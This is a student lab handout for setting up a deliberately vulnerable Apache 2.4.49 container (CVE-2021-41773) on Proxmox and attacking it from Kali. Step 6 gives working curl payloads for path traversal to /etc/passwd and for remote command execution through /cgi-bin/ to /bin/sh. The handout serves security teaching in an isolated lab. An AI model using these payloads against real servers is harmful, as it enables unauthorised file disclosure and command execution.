# Build your own target: apache-path-traversal

A one-page handout for students. You'll stand up your own vulnerable Apache target
on Proxmox, then attack it from your Kali box. All work stays on the classroom
network — never expose this VM to the internet.

**You'll end up with:**

- An Ubuntu 22.04 LXC on `vmbr1`, VLAN **10**, with a DHCP address.
- Apache 2.4.49 (CVE-2021-41773) listening on port 80.
- SSH listening on port 22 so you can log in and poke around.
- A flag at `/var/www/flag.txt`.

---

## 1. Create the container in Proxmox

In the Proxmox web UI, click **Create CT** (top-right).

| Tab        | Field              | Value                                               |
|------------|--------------------|-----------------------------------------------------|
| General    | Hostname           | `apache-target-<your-initials>`                     |
|            | Password           | pick one you'll remember (this is the root login)   |
|            | Unprivileged       | **uncheck** (we need a privileged container)        |
| Template   | Template           | `ubuntu-22.04-standard` (download it if missing)    |
| Disks      | Disk size          | 8 GB                                                |
| CPU        | Cores              | 2                                                   |
| Memory     | Memory             | 2048 MB                                             |
|            | Swap               | 512 MB                                              |
| Network    | Bridge             | **vmbr1**                                           |
|            | VLAN Tag           | **10**                                              |
|            | IPv4               | **DHCP**                                            |
|            | IPv6               | DHCP (or off)                                       |
| DNS        | leave defaults     |                                                     |
| Confirm    | **Start after created** | **check**                                      |

After it boots, open the container's **Options** tab → **Features** → **Edit**
and tick **nesting**. Reboot the container from the **Summary** tab.

> Nesting lets systemd run inside the LXC, which `sshd` and `httpd` both need.

---

## 2. Open a console and find the IP

From the container's page, click **>_ Console**. Log in as `root` with the
password you set.

```bash
ip -4 addr show eth0
```

Write down the IP on the `inet` line (something like `10.10.10.42`). This is
what you'll point Kali at.

---

## 3. Copy the build script into the container

Pick **one** of these:

**A. Paste it in.** In the console:

```bash
nano /root/build-manual.sh
```

Paste the contents of `packs/lab/apache-path-traversal/target/build-manual.sh`
from the lab repo, save (`Ctrl-O`, `Enter`, `Ctrl-X`).

**B. Pull it from GitHub** (needs internet from the container):

```bash
apt-get update && apt-get install -y curl
curl -fL -o /root/build-manual.sh \
  https://raw.githubusercontent.com/direwolfsecurity/labs/main/packs/lab/apache-path-traversal/target/build-manual.sh
```

---

## 4. Run the build

```bash
cd /root
bash build-manual.sh
```

It will:

1. Ask you to set a password for a sudo user named `tester` (type it twice).
2. Install build tools and `openssh-server`.
3. Download Apache 2.4.49 (checksum verified) and compile it under `/opt/httpd`.
4. Write the vulnerable config and start the `httpd` service.
5. Print the exact `curl` and `ssh` commands to try from Kali.

The compile takes a few minutes. If a step fails, the error and the last
40 lines of the relevant log are shown on screen; logs live in
`/var/tmp/apache-path-traversal-build/`.

---

## 5. Smoke-test from inside the container

```bash
curl -sI http://127.0.0.1/
systemctl status httpd sshd --no-pager
```

You want `HTTP/1.1 200 OK` from curl and both services `active (running)`.

---

## 6. Attack it from Kali

Switch over to your Kali VM (also on vmbr1 / VLAN 10). Replace `<TARGET-IP>`
with the address from step 2.

```bash
nmap -sT <TARGET-IP>
nmap -sV -p 80 <TARGET-IP>
curl -s --path-as-is "http://<TARGET-IP>/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd"
curl -s --path-as-is --data "echo Content-Type: text/plain; echo; cat /var/www/flag.txt" \
    "http://<TARGET-IP>/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```

If you want a shell on the target for troubleshooting (not part of the lab tasks):

```bash
ssh tester@<TARGET-IP>
```

---

## Troubleshooting

| Symptom                               | What to check                                                       |
|---------------------------------------|---------------------------------------------------------------------|
| `ip addr` shows no IPv4 on eth0       | VLAN tag isn't 10, or vmbr1 isn't the bridge. Re-open Network tab.  |
| `systemctl` says "Failed to connect to bus" | Nesting isn't on. Options → Features → tick **nesting**, reboot. |
| curl to `/icons/...` returns 500      | Apache didn't restart after config change: `systemctl restart httpd`. |
| curl to `/icons/...` returns 403      | You hit the DocumentRoot instead of the alias — URL must start with `/icons/`. |
| curl times out from Kali              | Kali isn't on VLAN 10, or Proxmox firewall is blocking. Ping first. |
| Build fails on `make`                 | Container ran out of RAM. Raise Memory to 2048 MB and rerun.        |

---

## When you're done

Stop the container from Proxmox (or `shutdown -h now` in the console). Your
teacher will tell you whether to delete it or keep it for the next class.
